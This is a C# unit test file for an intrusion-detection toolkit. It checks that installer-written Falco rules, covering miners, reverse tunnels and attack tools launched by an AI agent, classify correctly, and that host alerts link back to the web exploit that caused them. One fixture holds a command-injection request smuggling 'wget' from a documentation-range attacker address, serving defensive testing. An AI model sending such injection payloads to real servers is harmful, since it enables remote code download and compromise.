using System.Text.RegularExpressions;
using XrCopilotLab.Intrusion.Mcp.Core.Analysis;
using XrCopilotLab.Intrusion.Mcp.Core.Models;
using Xunit;

namespace XrCopilotLab.Intrusion.Mcp.Core.Tests;

/// <summary>The Falco rules <c>install.sh --with falco</c> writes (deploy/linux/guardians.sh) and the attack type the
/// toolkit gives each: the installer and the classifier must say the same thing. RFC 5737 addresses only.</summary>
public partial class FalcoToolkitRulesTests
{
    private static readonly DateTimeOffset T0 = new(2026, 12, 6, 3, 0, 0, TimeSpan.Zero);

    /// <summary>Every rule the installer writes, with the type it must land on.</summary>
    private static readonly Dictionary<string, AttackType> Expected = new(StringComparer.Ordinal)
    {
        ["XRC SSH authorized keys changed"] = AttackType.Persistence,
        ["XRC Account created or changed"] = AttackType.Persistence,
        ["XRC Crypto miner started"] = AttackType.CryptoMining,
        ["XRC Web service started a download tool"] = AttackType.SuspiciousExecution,
        ["XRC Reverse tunnel client started"] = AttackType.SuspiciousExecution,
        ["XRC Program posing as a kernel worker"] = AttackType.SuspiciousExecution,
        ["XRC Attack agent proof file written"] = AttackType.SuspiciousExecution,
        ["XRC Attack implant beacon or autostart"] = AttackType.SuspiciousExecution,
        ["XRC Privilege enumeration script run"] = AttackType.PrivilegeEscalation,
        ["XRC Attack tool started by an AI agent"] = AttackType.SuspiciousExecution,
    };

    private static string Installer()
    {
        for (var dir = new DirectoryInfo(AppContext.BaseDirectory); dir is not null; dir = dir.Parent)
        {
            var path = Path.Combine(dir.FullName, "deploy", "linux", "guardians.sh");
            if (File.Exists(path)) return File.ReadAllText(path);
        }
        throw new FileNotFoundException("deploy/linux/guardians.sh not found above the test directory");
    }

    /// <summary>The rules of the installer's Falco file: name and tags.</summary>
    private static List<(string Rule, string Tags)> Rules()
    {
        var text = Installer();
        var start = text.IndexOf("/etc/falco/rules.d/xrcopilotlab.yaml <<'YAML'", StringComparison.Ordinal);
        Assert.True(start >= 0, "the Falco rules file is no longer written by guardians.sh");
        var file = text[start..text.IndexOf("\nYAML\n", start, StringComparison.Ordinal)];
        return RuleRegex().Matches(file).Select(m => (m.Groups[1].Value.Trim(), m.Groups[2].Value.Replace(" ", ""))).ToList();
    }

    [Fact]
    public void The_installer_writes_exactly_the_rules_the_toolkit_knows()
    {
        var names = Rules().Select(r => r.Rule).ToList();

        Assert.Equal(Expected.Keys.Order(StringComparer.Ordinal), names.Order(StringComparer.Ordinal));
    }

    [Fact]
    public void Each_rule_of_the_installer_lands_on_its_type_with_the_tags_it_carries()
    {
        foreach (var (rule, tags) in Rules())
        {
            // A harmless command: the type must come from the rule's name and tags, as it does for a real alert.
            var command = rule.Contains("miner", StringComparison.OrdinalIgnoreCase) ? "/tmp/.x/xmrig" : "true";
            var alert = new LogEvent(T0, LogEventKind.HostAlert, LogOrigin.Falco, "", Rule: rule, Detail: tags, Command: command);
            Assert.True(Expected[rule] == AttackCatalog.FromHostAlert(alert), $"{rule} [{tags}] is {AttackCatalog.FromHostAlert(alert)}, expected {Expected[rule]}");
        }
    }

    [Fact]
    public void A_download_tool_below_the_web_server_goes_to_the_address_that_sent_the_exploit_and_is_critical()
    {
        var events = new List<LogEvent>
        {
            new(T0, LogEventKind.WebRequest, LogOrigin.WebAccess, "203.0.113.50", Method: "GET", Path: "/cgi-bin/ping?host=;wget http://203.0.113.50/x", Status: 200, Rule: "command-injection"),
            new(T0.AddMinutes(1), LogEventKind.HostAlert, LogOrigin.Falco, "", User: "www-data", Rule: "XRC Web service started a download tool",
                Detail: "host,process,mitre_execution,T1105", Priority: 2, Command: "wget http://203.0.113.50/x", Parent: "sh < php-fpm8.3 < nginx"),
        };

        var alert = HostAlertLinker.Link(events).Single(e => e.Kind == LogEventKind.HostAlert);

        Assert.Equal(("203.0.113.50", HostAlertLinker.WebExploit), (alert.SourceIp, alert.LinkedBy));
        Assert.Equal(Severity.Critical, ThreatAnalyzer.HostAlertSeverity(alert));
    }

    [Fact]
    public void An_attack_agents_step_inside_is_never_the_toolkits_own_maintenance()
    {
        foreach (var (rule, tags) in Rules().Where(r => Expected[r.Rule] is AttackType.SuspiciousExecution or AttackType.PrivilegeEscalation))
        {
            var alert = new LogEvent(T0, LogEventKind.HostAlert, LogOrigin.Falco, "", User: "root", Rule: rule, Detail: tags, Command: "true");
            Assert.False(MaintenanceWindows.AppliesTo(alert), rule);
        }
    }

    [GeneratedRegex(@"^- rule: (.+)$[\s\S]*?^  tags: \[([^\]]*)\]", RegexOptions.Multiline)]
    private static partial Regex RuleRegex();
}
